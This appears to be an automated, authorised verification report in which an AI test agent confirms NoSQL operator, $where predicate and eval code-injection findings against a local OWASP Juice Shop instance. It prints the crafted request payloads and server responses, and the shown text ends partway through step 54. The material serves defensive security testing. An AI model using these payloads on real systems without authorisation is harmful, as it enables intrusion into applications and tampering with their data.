# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 22:22 UTC · AppSec Verifier 0.1.0a1 (f82d7b8f, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 22:22 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 5/5 scheduled findings started (100%)
- **Undecided** 1 no progress (by attempt)
- **Test agent** 43 model calls · 336.71s · $1.2290 at API prices
- **Presentation** 5 model calls · 63.94s · $0.3295 at API prices
- **Evidence QA** 12 model calls · 190.68s · $1.2019 at API prices

## Summary

🟥 **4 verified** · 🟨 1 undecided · 5 of 110 findings selected

**Confirmed by assessment severity** 4 high

**Findings requiring review (2)**

- [T-050](#t-050) · 3 open evidence issues
- [T-035](#t-035) · 1 open evidence issue

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| NoSQL injection | 3 | 3 | 2 | 0 | 1 | 0 | 0 |
| Code injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### NoSQL injection · 2 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-034](#t-034) · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18 | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-062](#t-062) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided | [T-081](#t-081) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |

### Code injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 3 open evidence issues | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 1 open evidence issue | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-034](#t-034) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-050](#t-050) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

## Tested findings

### NoSQL injection

<a id="t-034"></a>
#### 🟥 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 22:24 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 17, 22: 8.96; true condition, steps 18, 20, 23, 25: 8.96; false condition, steps 19, 21, 24, 26: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 3 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| 5 | `GET /rest/track-order/x` | anonymous | 200, 45 bytes |
| 6 | `GET /rest/track-order/x%27%20%26%26%20%28530690%3D%3D%3D530690%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 7 | `GET /rest/track-order/x%27%20%26%26%20%28530690%3D%3D%3D531788%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 8 | `GET /rest/track-order/x%27%20%26%26%20%28531788%21%3D%3D530690%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 9 | `GET /rest/track-order/x%27%20%26%26%20%28531788%21%3D%3D531788%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 10 | `GET /rest/track-order/x` | anonymous | 200, 45 bytes |
| 11 | `GET /rest/track-order/x%27%20%26%26%20%28530690%3D%3D%3D530690%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 12 | `GET /rest/track-order/x%27%20%26%26%20%28530690%3D%3D%3D531788%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 13 | `GET /rest/track-order/x%27%20%26%26%20%28531788%21%3D%3D530690%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| 14 | `GET /rest/track-order/x%27%20%26%26%20%28531788%21%3D%3D531788%29%20%26%26%20%27y%27%3D%3…` | anonymous | 200, 78 bytes |
| **17** | `GET /rest/track-order/5267-52a4584c4342735c` | anonymous | 200, 351 bytes |
| **18** | `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D475850%29%20%…` | anonymous | 200, 351 bytes |
| **19** | `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D481212%29%20%…` | anonymous | 200, 98 bytes |
| … | 7 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png](evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png)

![Evidence image evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png](evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker appends a JavaScript boolean predicate to a known orderId in GET /rest/track-order/:id. When the predicate is true the server's $where clause still matches the real order and returns its stored data (e.g. totalPrice 8.96); when false, no document matches and the id is merely echoed back with no order data, proving the attacker-supplied JS executes inside the database's $where evaluati…
```

**Normal request · step 17** · `GET /rest/track-order/5267-52a4584c4342735c` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with a real orderId, no injection
```

```http
GET /rest/track-order/5267-52a4584c4342735c HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,
```

**Attack · step 18** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D475850%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Same orderId with an injected true predicate appended
⟦totalPrice":8.96⟧: true predicate still matches the real stored order
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (475850===475850) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","⟦totalPrice":8.96⟧,
```

**Control · step 19** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D481212%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Same orderId with an injected false predicate appended
⟦5267-52a4584c4342735c' && (475850===481212) && 'y'=='y⟧: false predicate suppresses the match and only the raw id is echoed
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (475850===481212) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦5267-52a4584c4342735c' && (475850===481212) && 'y'=='y⟧"}]}
```

**Attack · step 20** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28481212%21%3D%3D475850%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true-predicate variant, repeat
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (481212!==475850) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,
```

**Control · step 21** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28481212%21%3D%3D481212%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false-predicate variant, repeat
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (481212!==481212) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c' && (481212!==481212) && 'y'=='y"}]}
```

**Normal request · step 22** · `GET /rest/track-order/5267-52a4584c4342735c` as anonymous → 200, 351 bytes

```text
Test agent: Baseline repeated
```

```http
GET /rest/track-order/5267-52a4584c4342735c HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,
```

**Attack · step 23** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D475850%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: True predicate repeated
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (475850===475850) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,
```

**Control · step 24** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28475850%3D%3D%3D481212%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: False predicate repeated
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (475850===481212) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c' && (475850===481212) && 'y'=='y"}]}
```

**Attack · step 25** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28481212%21%3D%3D475850%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true variant repeated
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (481212!==475850) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,
```

**Outcome · step 26** · `GET /rest/track-order/5267-52a4584c4342735c%27%20%26%26%20%28481212%21%3D%3D481212%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false variant repeated, no order data returned
```

```http
GET /rest/track-order/5267-52a4584c4342735c' && (481212!==481212) && 'y'=='y HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-52a4584c4342735c' && (481212!==481212) && 'y'=='y"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 22 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-52a4584c4342735c' && {{predicate}} && 'y'=='y
Responses  baseline 200, 45 B · 200, 351 B; crafted 200, 78 B · 200, 351 B · 200, 98 B

the agent said: "Injecting a boolean predicate into the id for a real orderId controls whether that order record is returned, proving the $where predicate is attacker-controlled."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-exchanges.json`, `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png` · [test details](#details-t-034)

<a id="t-062"></a>
#### 🟥 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-21 22:26 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 6, 9: no engine error; syntax break '$regex', steps 5, 8: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **5** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **7** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **10** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 13 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 14 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 15 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 16 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 17 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 18 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 19 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 20 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| … | 12 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png)

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png)

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-f8293d146db101eb-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attacker (account-1) sent PATCH /rest/products/reviews with id set to a broken $regex operator; server returned 500. A balanced $regex in id returned 200. This shows id is used unvalidated as a MongoDB operator, not a literal identifier, letting an attacker's id value match by pattern instead of exact ownership.
```

**Attack · step 5** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: PATCH with syntactically broken $regex operator as id
Verifier's observation: engine error
⟦"id":{"$regex":"(vrf08641015cd745bf4"}⟧: Unbalanced regex as id filter causes backend error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf08641015-updated",⟦"id":{"$regex":"(vrf08641015cd745bf4"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: PATCH with balanced/valid $regex operator as id
Verifier's observation: no engine error
⟦"id":{"$regex":"vrf08641015cd745bf4"}⟧: Balanced regex with same payload is accepted
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf08641015-updated",⟦"id":{"$regex":"vrf08641015cd745bf4"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 7** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
Test agent: Read-back after balanced control
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Repeat broken $regex operator (second run)
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf08641015-updated","id":{"$regex":"(vrf08641015cd745bf4"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat balanced $regex operator (second run)
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf08641015-updated","id":{"$regex":"vrf08641015cd745bf4"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 10** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
Test agent: Second read-back confirming stable behaviour
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 27 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 41 B · 200, 369 B; crafted 500 · 200 · 200, 41 B · 200, 369 B

the agent said: "Sending an operator object as id in PATCH /rest/products/reviews matches reviews via NoSQL operator and updates another author's review message, proving missing ownership check."

experiment check: the selected text is part of a sent value, so its presence may be an echo
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-exchanges.json`, `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-943 · injection | not-reviewed | 2026-12-21 22:28 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 4 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 11 | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| 12 | `GET /rest/products/1/reviews` | account-1 | 200, 399 bytes |
| 13 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 16 | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| 17 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| 18 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 20 | `GET /rest/products/2/reviews` | account-1 | 200, 171 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 18, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 316 B · 200, 399 B · 200, 476 B · 200, 429 B; crafted 400 · 404 · 403, 23 B

the agent said: "req.body.id is passed unchanged into findOne/update filters; a non-matching literal id returns 404, but {"$ne":-1} matches an arbitrary review (one account-1 has not yet liked) and increments its likesCount."

experiment check: the controls stopped at step 18, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har` · [test details](#details-t-081)

### Code injection

<a id="t-050"></a>
#### 🟥 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-21 22:30 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) | 3 open evidence issues |

**What the test showed:** Code injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 46, 56: 302; baseline input, read with /profile, steps 47, 57: 200; true condition, steps 48, 52, 58, 62: 302, the same answer; true condition, read with /profile, steps 49, 53, 59, 63: its result returned; false condition, steps 50, 54, 60, 64: 302, the same answer; false condition, read with /profile, steps 51, 55, 61, 65: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5116 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5114 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5116 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 5114 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 200, 5119 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| 21 | `GET /profile` | account-1 | 200, 5117 bytes |
| 22 | `POST /profile` | account-1 | 302, 30 bytes |
| 23 | `GET /profile` | account-1 | 500, 1044 bytes |
| 24 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-2.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 65.

```text
Test agent's account: An attacker who sets their own username to a JS expression gets it evaluated server-side with eval() when /profile renders: the page shows the computed arithmetic result instead of the literal string. Two different expressions produced two different results, confirming real evaluation, not a fixed cached value.
```

**Normal request · step 46** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to plain baseline string
```

```http
POST /profile HTTP/1.1

{"username":"vrfc80dbf29"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 47** · `GET /profile` as account-1 → 200, 5112 bytes

```text
Test agent: Load profile page with baseline username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 48** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to expression #{1115*5985/*vrfc80dbf29*/}
⟦#{1115*5985/*vrfc80dbf29*/}⟧: Attacker-controlled expression sent as username
```

```http
POST /profile HTTP/1.1

{"username":"⟦#{1115*5985/*vrfc80dbf29*/}⟧"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 49** · `GET /profile` as account-1 → 200, 5123 bytes

```text
Test agent: Page renders evaluated product 6673275, not the literal text sent
Verifier's observation: its result returned
⟦6673275⟧: Server returned the computed product, not literal input
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6673275⟧</p>
```

**Attack · step 50** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to a different expression #{1115+5985/*vrfc80dbf29*/}
```

```http
POST /profile HTTP/1.1

{"username":"#{1115+5985/*vrfc80dbf29*/}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 51** · `GET /profile` as account-1 → 200, 5120 bytes

```text
Test agent: Page renders evaluated sum 7100, distinct from step 49's result
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">7100</p>
```

**Attack · step 52** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to a third distinct expression #{1115*5986/*...*/}
⟦#{1115*5986/*vrfc80dbf29*/}⟧: Distinct expression, confirming results are not identical/merged
```

```http
POST /profile HTTP/1.1

{"username":"⟦#{1115*5986/*vrfc80dbf29*/}⟧"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 53** · `GET /profile` as account-1 → 200, 5123 bytes

```text
Test agent: Page renders 6674390, differing from step 49's 6673275 for a similar expression
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">6674390</p>
```

**Normal request · step 56** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfc80dbf29⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 57** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5112 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 54** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
